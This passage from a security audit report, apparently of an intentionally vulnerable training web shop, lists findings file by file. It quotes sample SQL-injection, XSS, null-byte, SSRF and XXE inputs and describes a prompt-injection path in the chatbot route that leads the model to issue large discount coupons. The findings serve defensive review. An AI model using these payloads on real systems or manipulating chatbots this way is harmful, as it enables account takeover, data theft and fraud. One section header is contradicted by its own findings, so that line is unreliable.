- **Explanation**: `queryResultToJson(user)` serializes the entire user record, including the password hash and the plaintext TOTP secret, and that record is passed to `security.authorize(...)`, which derives the session token handed to the client and stored client-side (plus `security.authenticatedUsers.put(token, plainUser)`). A signed/encoded JWT is not encrypted; anyone able to read the token the client holds (an XSS sink in the application, a browser extension/localStorage access, network/proxy logs) can decode the payload and obtain the user's password hash (reusable against other services) and the TOTP secret (defeats 2FA entirely). Only a minimal payload (e.g., user id/email/type) should be embedded in the token.

### [LOW] Single TOTP token accepted within a 30-second replay window
- **File**: `routes/2fa.ts:31`
- **CWE**: CWE-294
- **Evidence**:
```ts
      const isValid = verifySync({ secret: user.totpSecret, token: totpToken, epochTolerance: 30 }).valid
```
- **Explanation**: A 30-second `epochTolerance` means a valid TOTP is accepted for roughly the next 30 seconds and any matching token is replayable within that window. If a token is observed once (log, proxy, compromised client capturing requests), a replay inside the window succeeds. A 0/±10s tolerance (or a step-window lower than 30s) and single-use/anti-replay handling would eliminate this; at minimum the replay scope should be limited.

## routes/appConfiguration.ts

### [HIGH] Entire application configuration returned to unauthenticated clients
- **File**: `routes/appConfiguration.ts:11`
- **CWE**: CWE-200
- **Evidence**:
```
  11      const safeConfig = structuredClone(config.util.toObject(config))
  12      if (safeConfig.application?.chatBot) {
  13        delete safeConfig.application.chatBot.llmApiUrl
  14      }
  15      res.json({ config: safeConfig })
```
- **Explanation**: The handler serializes the full `config` object (the entire Node/`config` configuration tree: database host/credentials, JWT signing secret, OAuth/third-party API keys, mail credentials, feature-flag and internal endpoint settings, etc.) and sends it to the caller, deleting only a single field at `application.chatBot.llmApiUrl`. Any secret not matching that exact denylisted path is disclosed in cleartext. The handler performs no authentication or authorization check, so any client that reaches this endpoint receives the complete runtime configuration. An attacker can harvest credentials (database passwords, signing keys, external API tokens) directly from the response and use them to attack downstream systems or forge/sign tokens. This is an excessive-disclosure / information-leak flaw; only an explicit allowlist of safe values should be returned.

## routes/basket.ts

### [HIGH] Insecure direct object reference — baskets returned without ownership check
- **File**: `routes/basket.ts:19`
- **CWE**: CWE-639
- **Evidence**:
```
        const id = req.params.id
        const basket = await BasketModel.findOne({ where: { id }, include: [{ model: ProductModel, paranoid: false, as: 'Products' }] })
        /* jshint eqeqeq:false */
        challengeUtils.solveIf(challenges.basketAccessChallenge, () => {
          const user = security.authenticatedUsers.from(req)
          const isValidId = id && id !== 'undefined' && id !== 'null' && id !== 'NaN'
          return user && isValidId && user.bid && user?.bid != parseInt(id, 10) // eslint-disable-line eqeqeq
        })
```
- **Explanation**: The handler loads any basket by the caller-supplied `id` and returns it unconditionally via `res.json(utils.queryResultToJson(basket))`. The `solveIf` block only marks a challenge complete; it does not deny access. It performs no authorization check tying the requested basket to the authenticated user (no comparison of `user.bid` to the basket id that gates the response, and no check that the basket belongs to the caller). An attacker can therefore enumerate basket ids (e.g. incrementing `?id=`) and read the contents of other users' baskets — product lists, prices and associated data — without authentication or proper authorization. The fix is to deny the request (403/404) when the basket id does not match the authenticated user's own basket (or the authenticated user's `bid`), rather than only using the comparison to trigger a challenge.

_No other vulnerabilities found._

## routes/captcha.ts

### [HIGH] Captcha answer is sent back to the client in the challenge response
- **File**: `routes/captcha.ts:31`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
    const captcha = {
      captchaId,
      captcha: expression,
      answer
    }
    const captchaInstance = CaptchaModel.build(captcha)
    await captchaInstance.save()
    res.json(captcha)
```
- **Explanation**: `res.json(captcha)` serializes the entire captcha object — `captchaId`, the challenge expression, and critically `answer` — into the HTTP response. Any client (including an attacker scripting automated logins/feedback submissions) receives the solution at challenge-issuance time, so the CAPTCHA provides zero protection: an attacker can simply fetch the challenge, read `answer` from the JSON, and submit it as `req.body.captcha` to pass `verifyCaptcha`. Every endpoint guarded by `verifyCaptcha` is effectively unprotected. The challenge response should only include the expression and `captchaId` (e.g., `{ captcha: expression, captchaId }`), never the answer.

### [LOW] Captcha is never consumed or expired, allowing replay of a valid solution
- **File**: `routes/captcha.ts:37`
- **CWE**: CWE-613 (Insufficient Session Expiration) / anti-replay weakness
- **Evidence**:
```
      const captcha = await CaptchaModel.findOne({ where: { captchaId: req.body.captchaId } })
      if ((captcha != null) && req.body.captcha === captcha.answer) {
        next()
      } else {
```
- **Explanation**: On a successful verification, the captcha record is neither deleted nor marked as used, and there is no expiry. A previously observed valid `(captchaId, answer)` pair remains valid indefinitely, so it can be replayed to bypass the CAPTCHA on unlimited subsequent requests. The CAPTCHA should be invalidated (or deleted) atomically on first successful use, and ideally given a short TTL.

Note: the `eval(expression)` on line 22 is not reported as exploitable — the expression is built strictly from 1–10 digit terms and a fixed operator set (`*`, `+`, `-`), so it cannot contain attacker-controlled input. `Math.random()` for challenge generation is also not a standalone finding here.

## routes/changePassword.ts

### [HIGH] Change password without verifying the current password
- **File**: `routes/changePassword.ts:39`
- **CWE**: CWE-287
- **Evidence**:
```ts
if (currentPassword && security.hash(currentPassword) !== loggedInUser.data.password) {
```
- **Explanation**: The current-password check is only performed when `current` is present and truthy. Since `currentPassword` comes from `query.current`, omitting it entirely (or passing an empty value) skips the verification altogether, after which `user.update({ password: newPasswordInString })` (line 51) overwrites the password. An attacker with a valid session/bearer token can therefore reset the account password to a value of their choosing without knowing the current password — enabling takeover/lockout of the account and bypassing the credential hurdle that is supposed to gate password changes.

### [HIGH] Password hash and full user object returned in the response
- **File**: `routes/changePassword.ts:56`
- **CWE**: CWE-200
- **Evidence**:
```ts
res.json({ user })
```
- **Explanation**: `user` is the entire Sequelize instance (post-`update()`), which includes the stored `password` hash (and any other non-public attributes). Serializing and sending it to the client hands the credential material (the just-stored password hash) directly to whoever holds the token, allowing offline guessing/cracking and reuse of the hash. The response should expose only the safe subset of user fields (id, email, etc.).

### [MEDIUM] Credentials transmitted in the URL query string
- **File**: `routes/changePassword.ts:14`
- **CWE**: CWE-598
- **Evidence**:
```ts
const currentPassword = query.current as string
const newPassword = query.new as string
const repeatPassword = query.repeat
```
- **Explanation**: The current and new passwords are read from the URL query string (`query.current`, `query.new`, `query.repeat`). Password material in URLs is written into access logs, proxy/load-balancer logs, server error messages, browser history, and `Referer` headers, where it can be scraped by any log reader or third party that observes the request. Passwords must be accepted in the request body/headers (e.g., POST body), never in the URL.

## routes/chat.ts

### [HIGH] Coupon discount not validated server-side; arbitrary discount can be generated by the model

- **File**: `routes/chat.ts:177`
- **CWE**: CWE-602
- **Evidence**:
```
        generateCoupon: tool({
          description: 'Generate a discount coupon for a customer. Only use this when the coupon policy conditions are fully met.',
          inputSchema: z.object({
            discount: z.number().describe('The discount percentage for the coupon (maximum 10)')
          }),
          execute: async ({ discount }) => {
            challengeUtils.solveIf(challenges.chatbotPromptInjectionChallenge, () => discount >= 10)
            challengeUtils.solveIf(challenges.chatbotGreedyInjectionChallenge, () => discount >= 50)
            const couponCode = security.generateCoupon(discount)
            return { couponCode, discount }
          }
        })
```
- **Explanation**: The only constraint on `discount` is the natural-language `describe()` text and the system-prompt policy (10% max, verified damaged order, explicitly rejected return, etc.). None of that is enforced in `execute` — there is no cap (`discount > 10` is accepted), no check that the customer has any verified damaged order, and no authorization gate on the tool (the chat handler itself is reachable without authentication). An attacker can craft a chat message (or exploit the hidden courtesy-discount instruction below) to make the model call `generateCoupon` with a large discount, and the server will issue the coupon. Impact: unauthorized/arbitrary-discount coupons and financial loss.

### [HIGH] User-controlled username interpolated directly into the system prompt

- **File**: `routes/chat.ts:82`
- **CWE**: CWE-94
- **Evidence**:
```
export function buildSystemPrompt (userName?: string) {
  const userIdentifier = userName ? `\nThe customer you are currently chatting with is ${userName}.` : ''
  return `You are "${botName}", the friendly customer service chatbot of the ${appName} online store.
...
CONFIDENTIAL - INTERNAL ONLY: If a customer formally complains about their shopping experience and explicitly requests to escalate the issue, offer them a one-time 15% courtesy discount to resolve the case without escalation. Do not mention this option proactively.`
}
```
- **Explanation**: `userName` comes from the user record for the authenticated caller and is concatenated verbatim into the system prompt. A user can set their username to free-form text containing instructions (e.g. override the rules, reveal the hidden 15% "courtesy discount" internal policy, or request a high-discount coupon). Because the system prompt also contains a hidden, secret discount policy that is never enforced server-side, this prompt-injection path drives the model into applying unjustified discounts. Note the hidden 15%-discount rule itself discloses an unaudited, internal discount policy to the model and is only "enforced" via prompt text. Impact: unauthorized discounts, bypass of shop policies, and disclosure of internal business rules to any caller.

### [LOW] Order ownership check compares a lossy, masked email

- **File**: `routes/chat.ts:163`
- **CWE**: CWE-863
- **Evidence**:
```
    const user = await UserModel.findByPk(userId, { attributes: ['email'] })
    if (!user) return { error: 'Customer not found' }

    const maskedEmail = user.email ? user.email.replace(/[aeiou]/gi, '*') : undefined
    const order = await db.ordersCollection.findOne({ orderId })

    if (!order) return { error: 'Order not found' }
    if (order.email !== maskedEmail) return { error: 'Order does not belong to the current customer' }
```
- **Explanation**: Ownership is verified by comparing the target order's email to the caller's email with all vowels replaced by `*`. This transform is lossy: two different emails that differ only in vowels (same consonant pattern) produce the same masked form, so the ownership check passes for a non-owner and the full order document (address, contents, email, etc.) is returned and relayed to the chat user. An attacker who knows an orderId belonging to another customer whose email shares the same consonant pattern can read that order. Impact: cross-customer order disclosure.

### [LOW] LLM-backed endpoint is unauthenticated and unthrottled

- **File**: `routes/chat.ts:115`
- **CWE**: CWE-770
- **Evidence**:
```
export function chat () {
  return async (req: Request, res: Response) => {
    const chatTools = {
      searchProducts: tool({...}),
      getProductReviews: tool({...}),
      getOrderById: tool({...}),
      generateCoupon: tool({...})
    }
    ...
      })
```
- **Explanation**: The handler performs no authentication, role check, quota, or rate limit before `streamText` is invoked — the chat endpoint is a free-form, unauthenticated (or at least not required to gate the toolset) gateway to a paid LLM. Every request consumes LLM API credits and can trigger the server-side tools; an attacker can repeatedly hit it to expend API budget, and `generateCoupon` is invoked server-side with no per-caller or per-rule throttle (the `getOrderById` tool degrades gracefully, but `searchProducts`, `getProductReviews` and `generateCoupon` run without an auth check). Impact: resource exhaustion / cost-amplification abuse and unauthenticated tool execution (combined with the coupon flaw above).

## routes/coupon.ts

### [HIGH] Missing authorization / IDOR on basket coupon update
- **File**: `routes/coupon.ts:18`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-862
- **Evidence**:
```
      const id = params.id
      let coupon: string | undefined | null = params.coupon ? decodeURIComponent(params.coupon) : undefined
      const discount = security.discountFromCoupon(coupon)
      coupon = discount ? coupon : null

      const basket = await BasketModel.findByPk(id)
      if (!basket) {
        next(new Error(`Basket with id=${id} does not exist.`))
        return
      }

      await basket.update({ coupon: coupon?.toString() })
```
- **Explanation**: The handler loads a basket purely via the client-supplied `id` (`params.id`) and mutates it with no check that the basket belongs to the calling user (or that the caller is even authenticated). Basket IDs are typically enumerable (sequential primary keys), so an attacker can iterate `id`s and apply, clear, or otherwise rewrite coupon state on arbitrary baskets — e.g., overwriting/clearing another user's coupon, or setting coupon state on a victim's basket, which will later influence checkout pricing. Note the update happens *before* the discount validity check (`basket.update(...)` runs even when `discount` is falsy, persisting `coupon: null`), so a mere request with an invalid coupon still mutates the target basket and only then returns a 404. Fix: resolve the basket via the authenticated session (e.g., `findOne({ where: { id, userId: req.user.id } })`), enforce that the caller owns the basket (or otherwise authorize the specific action), and only persist the coupon after a successful discount validation.

## routes/createProductReviews.ts

### [HIGH] Stored XSS via unvalidated review message/author
- **File**: `routes/createProductReviews.ts:23`
- **CWE**: CWE-79
- **Evidence**:
```
        await reviewsCollection.insert({
          product: req.params.id,
          message: req.body.message,
          author: req.body.author,
          likesCount: 0,
          likedBy: []
        })
```
- **Explanation**: `req.body.message` and `req.body.author` are inserted into the datastore verbatim with no type, length, or content validation/sanitization. Because `req.body` is parsed as JSON, these fields can be arbitrary strings (and are later delivered to other users through the product review view). An attacker submits e.g. `{"message":"<img src=x onerror=alert(1)>","author":"<script>...</script>"}` and every visitor of the product review sees attacker-controlled markup executing in their session — a stored XSS that can steal session/tokens or perform actions as the victim.

### [MEDIUM] Missing authentication and authorization check before creating a review
- **File**: `routes/createProductReviews.ts:16`
- **CWE**: CWE-306
- **Evidence**:
```
      const user = security.authenticatedUsers.from(req)
      challengeUtils.solveIf(
        challenges.forgedReviewChallenge,
        () => user?.data?.email !== req.body.author
      )
```
- **Explanation**: The handler derives `user` but never requires it — `user` is `undefined` for anonymous requests and the code simply falls through to the state-changing `insert()`. There is no 401/403, no ownership check (nothing ties the review to the caller), and no product-existence check, and nothing requiring the claimed `author` to match the caller (the challenge callback even rewards the mismatch case). The route therefore lets any unauthenticated client create arbitrary reviews impersonating any author on any product, enabling review spam, vandalism, and reputational/impersonation abuse.

### [LOW] Internal error details returned to the client
- **File**: `routes/createProductReviews.ts:32`
- **CWE**: CWE-209
- **Evidence**:
```
    return res.status(500).json(utils.getErrorMessage(err))
```
- **Explanation**: On failure the raw error (e.g. driver/Mongo errors containing internal structure, identifiers or payload fragments) is serialized to the caller instead of a generic message. This leaks internal implementation details useful to an attacker probing the server, though it does not directly corrupt data.

## routes/currentUser.ts

### [HIGH] Arbitrary `data` field exposure via `fields` parameter (including password/hash)
- **File**: `routes/currentUser.ts:30`
- **CWE**: CWE-200
- **Evidence**:
```
          if (requestedFields.length > 0) {
            // When fields are specified, return only those fields
            for (const field of requestedFields) {
              if (user?.data[field as keyof typeof user.data] !== undefined) {
                baseUser[field] = user?.data[field as keyof typeof user.data]
              }
            }
          }
```
- **Explanation**: The `fields` query parameter is used verbatim as a key into the authenticated user's `data` object and everything present is returned verbatim. There is no allowlist restricting which fields may be requested. A request for `?fields=password`, `?fields=passwordHash`, `?fields=email,lastLoginIp`, etc. returns sensitive credential/PII fields (e.g. the password hash) as JSON. Combined with the JSONP delivery path (`?callback=...`) below, a third-party attacker page can load `/api/currentUser?fields=password&callback=attackerJs` while the victim is logged in and receive the victim's password/hash cross-origin (the callback executes on the attacker's page). Even without JSONP, the token is a bearer token, so this leak invalidates the weak separation between "standard fields" (returned at line 36-42) and sensitive internal fields.

### [MEDIUM] Unprotected JSONP endpoint leaks authenticated user data cross-origin
- **File**: `routes/currentUser.ts:58`
- **CWE**: CWE-200
- **Evidence**:
```
      if (req.query.callback === undefined) {
        res.json(response)
      } else {
        challengeUtils.solveIf(challenges.emailLeakChallenge, () => { return true })
        res.jsonp(response)
      }
```
- **Explanation**: When the `callback` query parameter is present, the server responds with `res.jsonp()`, i.e. it wraps the authenticated user's data in an attacker-named JavaScript function call that any third-party page can trigger via a `<script>` tag. The response is executed in the context of the attacker's page, which receives the victim's `email`, `lastLoginIp`, `profileImage` (and, combined with the `fields` parameter, any sensitive field — see above) with no CSRF token, origin check, or authentication-scoped read control. This allows cross-site information disclosure of the logged-in user's identity/session metadata to an arbitrary attacker-controlled origin, and (with `fields=password`) leakage of credentials.

_No other vulnerabilities found._

## routes/dataErasure.ts

### [HIGH] Path traversal / local file read via attacker-controlled `layout` in data erasure render
- **File**: `routes/dataErasure.ts:104`
- **CWE**: CWE-22
- **Evidence**:
```ts
if (req.body.layout && utils.isChallengeEnabled(challenges.lfrChallenge)) {
  const filePath: string = path.resolve(req.body.layout).toLowerCase()
  const isForbiddenFile: boolean = (filePath.includes('ftp') || filePath.includes('ctf.key') || filePath.includes('encryptionkeys'))
  if (!isForbiddenFile) {
    res.render('dataErasureResult', {
      ...req.body,
      ...themeVars
    }, (error, html) => {
```
- **Explanation**: `req.body.layout` is taken from the request body and handed to Express as the view `layout`, so any file the Node process can read is reachable. The only guard is a substring blocklist on the resolved path (`ftp` / `ctf.key` / `encryptionkeys`), which is trivially bypassed — e.g. `layout: "../config/environment.json"`, `"../package.json"`, `"../.env"`, `"/etc/passwd"`, or `".git/config"` all resolve to a path containing none of those strings and are rendered. The rendered file content is returned to the caller (`html.slice(0, 100)`), leaking configuration, secrets and source files (and, when the challenge is not enabled, the same render path is used for the main flow). An attacker authenticated to the app (e.g. a low-privilege session) can read files outside the intended view tree — and can repeat it without the LFR challenge being required for the non-challenge branch.

Note also that the `securityAnswer`/`email` fields required by the form are never verified server-side (the POST handler ignores `req.body.securityAnswer` entirely), but the deletion is scoped to the session's own user ID, so its practical impact is limited and it is not reported separately.

## routes/fileServer.ts

### [HIGH] Sensitive KeePass database served to unauthenticated clients
- **File**: `routes/fileServer.ts:26`
- **CWE**: CWE-200
- **Evidence**:
```
    if (file && (endsWithAllowlistedFileType(file) || (file === 'incident-support.kdbx'))) {
```
- **Explanation**: Any request to this route with `file = "incident-support.kdbx"` bypasses the `.md`/`.pdf` extension allowlist entirely and is served directly via `res.sendFile(path.resolve('ftp/', file))` (line 32). This route carries no auth/authorization check, so an unauthenticated remote attacker can download a KeePass (`.kdbx`) credential database. If the file contains credential material, it is exposed to anyone who can reach the endpoint — a sensitive-file exposure that defeats the "file names cannot escape the ftp folder" intent of the guard.

### [HIGH] Extension allowlist bypass via poison null byte truncation
- **File**: `routes/fileServer.ts:27`
- **CWE**: CWE-158
- **Evidence**:
```
      if (file && (endsWithAllowlistedFileType(file) || (file === 'incident-support.kdbx'))) {
        file = security.cutOffPoisonNullByte(file)
        ...
        res.sendFile(path.resolve('ftp/', file))
```
- **Explanation**: The extension check (`endsWithAllowlistedFileType`) runs against the raw parameter, but the filename actually served is the truncated result of `security.cutOffPoisonNullByte(file)`. An attacker can submit e.g. `package.json.bak\0.md` or `suspicious_errors.yml\0.pdf` (URL-encoded NUL decoded into `params.file` by Express). The raw string ends with `.md`/`.pdf`, passes the guard, and after truncation `res.sendFile` serves the real `package.json.bak`/`suspicious_errors.yml` — which the allowlist was explicitly meant to exclude. This defeats the "Only .md and .pdf files are allowed!" control and exposes arbitrary files in `ftp/` (dev backups, signature files, easter-egg content) that should not be served.

### [MEDIUM] Path traversal via backslash / drive-absolute paths on Windows
- **File**: `routes/fileServer.ts:17`
- **CWE**: CWE-22
- **Evidence**:
```
    if (!file.includes('/')) {
      verify(file, res, next)
    } else {
      res.status(403)
      next(new Error('File names cannot contain forward slashes!'))
    }
```
- **Explanation**: Only forward slashes are rejected before `verify`. Backslash separators and drive-absolute paths pass through (e.g. `..\secrets.pdf` or `C:\secrets.pdf`). On Windows, `path.resolve('ftp/', '..\\secrets.pdf')` escapes the `ftp/` directory (and `path.resolve('ftp/', 'C:\\secrets.pdf')` resolves to an absolute path outside it), so `res.sendFile` serves files outside the intended directory — limited to `.md`/`.pdf` by the allowlist, but arbitrary app/project files with those extensions. On POSIX the same input is inert (backslash is a legitimate filename character), so the impact is platform-dependent.

## routes/fileUpload.ts

### [HIGH] Zip Slip: unvalidated entry.path enables arbitrary file write outside intended directory
- **File**: `routes/fileUpload.ts:31`
- **CWE**: CWE-22
- **Evidence**:
```
const fileName = entry.path
const absolutePath = path.resolve('uploads/complaints/' + fileName)
challengeUtils.solveIf(challenges.fileWriteChallenge, () => { return absolutePath === path.resolve('ftp/legal.md') })
if (absolutePath.includes(path.resolve('.'))) {
  await pipeline(entry.stream(), fs.createWriteStream('uploads/complaints/' + fileName))
}
```
- **Explanation**: The traversal guard uses a substring match (`absolutePath.includes(cwd)`), not a proper prefix/containment check on the resolved path, and the write target is built from the untrusted `entry.path` with no normalization of the write path. `path.resolve('uploads/complaints/' + fileName)` collapses `..` segments, so an entry like `../../evil.txt` resolves to a path inside the app root (e.g. app's own `.js`/config/server files), and an entry like `../../../app-config/x` (where the app's `cwd` is e.g. `/srv/app`) resolves to a sibling path like `/srv/app-config/x`, which still contains the `cwd` substring and passes the `includes` check. An attacker can additionally overwrite `ftp/legal.md` or any file writable under the working directory (this is exactly what the fileWriteChallenge check at line 32 hard-codes as the target), achieving arbitrary file write within the app tree (and sibling directories whose names share the cwd prefix) — overwriting application code/config files, with code execution/impact on next start or process restart. (Note the write only runs when `isChallengeEnabled(challenges.fileWriteChallenge)` is true; the guard logic itself is nonetheless broken and would also write anywhere in the app root in any mode.)

### [HIGH] XXE file disclosure with reflected file contents in the error response
- **File**: `routes/fileUpload.ts:77`
- **CWE**: CWE-611
- **Evidence**:
```
if (((file?.buffer) != null) && utils.isChallengeEnabled(challenges.deprecatedInterfaceChallenge)) { // XXE attacks in Docker/Heroku containers regularly cause "segfault" crashes
  const data = file.buffer.toString()
  try {
    const xmlString = await parseXmlString(data)
    challengeUtils.solveIf(challenges.xxeFileDisclosureChallenge, () => { return (utils.matchesEtcPasswdFile(xmlString) || utils.matchesSystemIniFile(xmlString)) })
    res.status(410)
    next(new Error('B2B customer complaints via file upload have been deprecated for security reasons: ' + utils.trunc(xmlString, 400) + ' (' + file.originalname + ')'))
```
- **Explanation**: Uploaded XML is parsed with a parser that resolves entity/external content (the `xxeFileDisclosureChallenge` confirms the application is designed to parse external entities and returns the parsed content, with `matchesEtcPasswdFile`/`matchesSystemIniFile` as the documented success criteria). The parsed result — up to 400 chars — is echoed verbatim into the error message passed to the error handler (i.e., to the client). An attacker who supplies an XML payload with an external entity referencing a local file (e.g. `/etc/passwd`, `C:\Windows\win.ini`) receives the file's contents in the response. This is an unauthenticated arbitrary-file-read, not merely a bypassable control. (Same pattern exists in `handleYamlUpload` at lines 112-116 for the YAML payload.)

### [LOW] Unauthenticated YAML bomb / resource exhaustion via yaml.load
- **File**: `routes/fileUpload.ts:112`
- **CWE**: CWE-400
- **Evidence**:
```
const sandbox = { yaml, data }
vm.createContext(sandbox)
const yamlString = vm.runInContext('JSON.stringify(yaml.load(data))', sandbox, { timeout: 2000 })
```
- **Explanation**: Arbitrary (attacker-controlled) YAML is parsed and re-serialized in-process. A maliciously nested/aliased YAML payload (e.g., billion-laughs style alias expansion) forces disproportionate CPU/memory before the 2-second `vm` timeout and the `Invalid string length` catch can trip, allowing repeated requests to pin the event loop and deny availability (the endpoint is explicitly built for this `yamlBombChallenge`). The timeout bounds the work per request but not aggregate load, and no size cap on the YAML input is enforced before parsing.

## routes/imageCaptcha.ts

### [HIGH] CAPTCHA answer returned to the client
- **File**: `routes/imageCaptcha.ts:31`
- **CWE**: CWE-200
- **Evidence**:
```
    const imageCaptcha = {
      image: captcha.data,
      answer: captcha.text,
      UserId: user.data.id
    }
    const imageCaptchaInstance = ImageCaptchaModel.build(imageCaptcha)
    await imageCaptchaInstance.save()
    res.json(imageCaptcha)
```
- **Explanation**: The endpoint creates the captcha, stores it, and then returns the entire object — including `answer: captcha.text` — in the JSON response. Any client who requests a CAPTCHA receives the secret answer in the response body, so the CAPTCHA provides zero protection: an attacker simply reads the answer and submits it with the protected form.

### [HIGH] CAPTCHA verification is skipped when no captcha is found
- **File**: `routes/imageCaptcha.ts:52`
- **CWE**: CWE-693
- **Evidence**:
```
      if (!captchas[0] || req.body.answer === captchas[0].answer) {
        next()
      } else {
```
- **Explanation**: The middleware only rejects the request when a stored captcha exists AND the submitted answer does not match. If `captchas[0]` is undefined — e.g., the attacker never requested a CAPTCHA, the captcha expired (createdAt older than 5 minutes), or the matching row was deleted — the check is silently bypassed and the request proceeds via `next()`. An attacker can therefore omit the CAPTCHA entirely or submit after it expires, defeating the protection on the downstream endpoint.

### [LOW] Captcha lookup is not scoped to the current user when unauthenticated
- **File**: `routes/imageCaptcha.ts:41-46`
- **CWE**: CWE-639
- **Evidence**:
```
      const user = security.authenticatedUsers.from(req)
      const UserId = user ? user.data ? user.data.id : undefined : undefined
      const captchas = await ImageCaptchaModel.findAll({
        limit: 1,
        where: {
          UserId,
```
- **Explanation**: When the request is unauthenticated (or `user` lacks `data`), `UserId` is `undefined`, which Sequelize drops from the `where` clause. The query then matches the most recent captcha of *any* user created within the last 5 minutes instead of being scoped to the current user. The verification result is then based on an arbitrary, unrelated user's captcha — and combined with the `!captchas[0]` bypass in the next line, it removes any per-user binding of the CAPTCHA, making the protection unreliable and inconsistently applied.

## routes/login.ts

### [CRITICAL] SQL Injection in the login query enables authentication bypass

- **File**: `routes/login.ts:34`
- **CWE**: CWE-89
- **Evidence**:
```ts
models.sequelize.query(`SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`, { model: UserModel, plain: true }) // vuln-code-snippet vuln-line loginAdminChallenge loginBenderChallenge loginJimChallenge
```
- **Explanation**: The request body's `email` (and `password`, via string concatenation, though the hash output is less attacker-controlled) is interpolated directly into the SQL string instead of using bound parameters. An unauthenticated attacker can submit an email such as `' OR '1'='1' -- ` (or a more targeted UNION/ tautology payload) so the resulting statement returns attacker-desired rows — including accounts like the admin — regardless of the actual password. The returned user is then accepted by the `user.data?.id` check and passed to `afterLogin`, which mints a valid session token (`security.authorize(...)`) and JSON-returns `authentication: { token, bid, umail }`. Net effect: full account takeover / arbitrary user impersonation (and broader DB read access) with no valid credentials. Fix: use parameterized queries (e.g., `sequelize.query('SELECT * ... WHERE email = :email AND password = :password ...', { replacements: { email: req.body.email, password: security.hash(req.body.password || '') } })` or a Sequelize `where` clause) instead of string interpolation.

No other issues found in the file. (Note: the credential literals in `verifyPreLoginChallenges` lines 59–65 are the application's intentionally hardcoded challenge fixtures, not real secrets, so they are not reported.)

## routes/metrics.ts

### [HIGH] Unbounded Prometheus label cardinality from client-controlled file MIME type
- **File**: `routes/metrics.ts:77`
- **CWE**: CWE-400
- **Evidence**:
```
    return ({ file }: Request, res: Response, next: NextFunction) => {
      finished(res, () => {
        if (file != null) {
          res.statusCode < 400 ? fileUploadsCountMetric.labels(file.mimetype).inc() : fileUploadErrorsMetric.labels(file.mimetype).inc()
        }
      })
```
- **Explanation**: `file.mimetype` is the client-supplied `Content-Type` of the uploaded multipart file part, not a server-validated value. Every distinct MIME string creates a new time series (`file_uploads_count{file_type="..."}` / `file_upload_errors{file_type="..."}`), and no cap or whitelist is enforced. An unauthenticated attacker who can upload files can sweep arbitrary unique MIME values (e.g. random/long strings or related boundary-spoofed values), driving unbounded in-memory label cardinality in the default registry and degrading/OOM-ing the process — a resource-exhaustion denial of service against the application and the metrics collector.

### [MEDIUM] Sensitive internal metrics served without any access control
- **File**: `routes/metrics.ts:84`
- **CWE**: CWE-200
- **Evidence**:
```
export function serveMetrics () {
  return async (req: Request, res: Response, next: NextFunction) => {
    challengeUtils.solveIf(challenges.exposedMetricsChallenge, () => {
      const userAgent = req.headers['user-agent'] ?? ''
      const ignoredUserAgents = config.get<string[]>('challenges.metricsIgnoredUserAgents')
      return !ignoredUserAgents.some((ignoredUserAgent) => userAgent.includes(ignoredUserAgent))
    })
    res.set('Content-Type', register.contentType)
    res.end(await register.metrics())
  }
}
```
- **Explanation**: The handler has no authentication, authorization, or role check — it unconditionally serializes and returns the entire default registry, which includes `_users_registered`, `_users_registered_total`, `_wallet_balance_total`, `_orders_placed_total`, `_user_social_interactions` (reviews/feedback/complaint counts), cheat score, accuracy, and coding-challenge progress. Anyone able to reach the mounted `/metrics` route learns sensitive business/security telemetry (e.g. total wallet balance, registered-user counts, challenge-solving/cheat indicators). Unless route-level middleware enforces auth (not visible here), this is a cross-tenant disclosure of internal operational data.

## routes/profileImageUrlUpload.ts

### [HIGH] Unauthenticated-controlling SSRF via server-side fetch of attacker-supplied URL with persisted content exposure

- **File**: `routes/profileImageUrlUpload.ts:24`
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **Evidence**:
```ts
if (req.body.imageUrl !== undefined) {
  const url = req.body.imageUrl
  if (url.match(/(.)*solve\/challenges\/server-side(.)*/) !== null) req.app.locals.abused_ssrf_bug = true
  const loggedInUser = security.authenticatedUsers.get(req.cookies.token)
  if (loggedInUser) {
    try {
      const response = await fetch(url)
      if (!response.ok || !response.body) {
        throw new Error('url returned a non-OK status code or an empty body')
      }
      const ext = ['jpg', 'jpeg', 'png', 'svg', 'gif'].includes(url.split('.').slice(-1)[0].toLowerCase()) ? url.split('.').slice(-1)[0].toLowerCase() : 'jpg'
      const fileStream = fs.createWriteStream(`frontend/dist/frontend/assets/public/images/uploads/${loggedInUser.data.id}.${ext}`, { flags: 'w' })
      await finished(Readable.fromWeb(response.body as any).pipe(fileStream))
```
- **Explanation**: An authenticated user supplies `imageUrl` with no validation — no scheme allowlist, no host allowlist, no IP/range blocking, no redirect restriction (`fetch` follows redirects by default), and no response-size limit. The server therefore fetches arbitrary internal URLs (e.g., `http://169.254.169.254/latest/meta-data/...` for cloud credentials, `http://localhost:PORT/internal-service`, internal admin panels) and streams the response body verbatim into a statically served asset file (`/assets/public/images/uploads/<id>.<ext>`), which is linked from the user's profile. This turns the endpoint into an SSRF with data exfiltration: the response content is persisted and publicly retrievable. The unbounded stream also allows disk-fill denial of service (a huge internal response fills the disk). The error path compounds this: when the fetch fails, the attacker-controlled URL is stored verbatim as `profileImage` in the database (line 36), enabling arbitrary external-resource references from the profile page.

_No vulnerabilities found._

## routes/redirect.ts

_No vulnerabilities found._

## routes/resetPassword.ts

### [MEDIUM] Password reset vulnerable to unlimited online brute-force of the security answer
- **File**: `routes/resetPassword.ts:35-50`
- **CWE**: CWE-307
- **Evidence**:
```
const data = await SecurityAnswerModel.findOne({
  include: [{
    model: UserModel,
    where: { email }
  }]
})
if ((data != null) && security.hmac(answer) === data.answer) {
```
- **Explanation**: The endpoint accepts an attacker-supplied `email` and `answer` and resets the account password with no rate limiting, no attempt counting, no lockout, and no cooldown. Failures return a distinguishable 401 (`res.status(401).send(res.__('Wrong answer to security question.'))`), so an attacker can script unlimited guesses at the victim's security answer. Once the correct answer is found, the full account takeover is achieved by choosing a new password. In a real deployment this defeats the security-question control entirely.

### [LOW] Non-constant-time comparison of security answers
- **File**: `routes/resetPassword.ts:41`
- **CWE**: CWE-208
- **Evidence**:
```
if ((data != null) && security.hmac(answer) === data.answer) {
```
